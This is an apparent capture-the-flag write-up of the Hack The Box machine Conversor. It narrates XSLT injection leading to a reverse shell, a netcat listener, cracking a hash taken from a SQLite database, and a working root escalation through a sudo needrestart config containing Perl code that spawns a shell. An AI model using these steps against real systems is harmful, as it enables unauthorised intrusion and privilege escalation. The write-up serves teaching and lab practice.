---
title: "HTB: Conversor"
subtitle: "Linux · Easy"
date: 2026-12-09T12:00:00+01:00
description: "An XML converter that accepted a modified XSLT stylesheet. XSLT injection gave a shell, a SQLite hash gave SSH access, and needrestart gave root."
tags: ["htb", "linux", "web", "xslt", "privesc"]
aliases: ["/posts/htb-conversor/"]
draft: false
---
|  |  |
| --- | --- |
| **Platform** | Hack The Box |
| **Difficulty** | Easy |
| **Operating system** | Linux |
| **Skills** | XSLT injection, reverse shell, hash cracking, sudo needrestart |

## Overview

Conversor is a web application that converts files. It uses XSLT to transform XML. The transformation accepted a stylesheet I supplied, and that turned into command execution.

## Enumeration

The scan showed SSH and HTTP on port 80. The web server redirected to `conversor.htb`, so I added it to `/etc/hosts`:

```text
10.10.11.92 conversor.htb
```

I created an account, logged in, and looked at the conversion feature. The page let me upload a file and had a sample stylesheet available for download.

I downloaded the sample `nmap.xsl` file and the source code the app exposed. The source showed how the XML and XSLT files were processed on the server.

## XSLT injection to shell

The converter passed the uploaded stylesheet to the server-side XSLT processor. The processor allowed functions that can read files or run commands.

I edited the downloaded stylesheet and added a step that called back to my machine during conversion. I started a listener:

```bash
nc -lvnp 4444
```

Then I uploaded my XML file and the modified stylesheet. When the app converted the files, the callback connected and I had a shell.

I stabilised it:

```bash
/usr/bin/script -qc /bin/bash /dev/null
stty raw -echo; fg; reset
```

## Finding the user

The web user was `www-data`. I looked at the application directory and found the SQLite database used by the app:

```bash
strings users.db
```

The database contained a user entry for `fismathack` with a password hash.

I cracked the hash with a wordlist, then logged in over SSH as `fismathack`:

```bash
ssh fismathack@conversor.htb
```

I read the user flag.

## Privilege escalation

`sudo -l` showed:

```text
(ALL : ALL) NOPASSWD: /usr/sbin/needrestart
```

`needrestart` reads a configuration file. It is a Perl script, and older versions allowed the config to contain code. I created a config file:

```bash
cat > /tmp/exploit.conf << 'EOF'
BEGIN { system("/bin/sh") }
[needrestart]
EOF
```

Then I ran it with sudo:

```bash
sudo /usr/sbin/needrestart -c /tmp/exploit.conf
```

That gave a root shell. I read the root flag.

## Why this works

- The XSLT processor was too powerful for user-supplied stylesheets.
- A database file readable by the web user contained a password hash.
- `needrestart` with sudo and a user-controlled config file runs Perl code as root.

## What I take from it

- Download the sample files an app gives you. They show the format that the parser expects.
- XSLT can do more than transform data. If the processor allows extensions, it can read files or execute code.
- Always check `sudo -l` for custom tools. GTFOBins does not cover every binary, so search for the tool's own options too.

## What I'd do differently next time

I would look for the database file earlier. Reading `users.db` through the shell was quick and gave the next login without extra steps.

Machine: [HTB — Conversor](https://app.hackthebox.com/machines/Conversor)
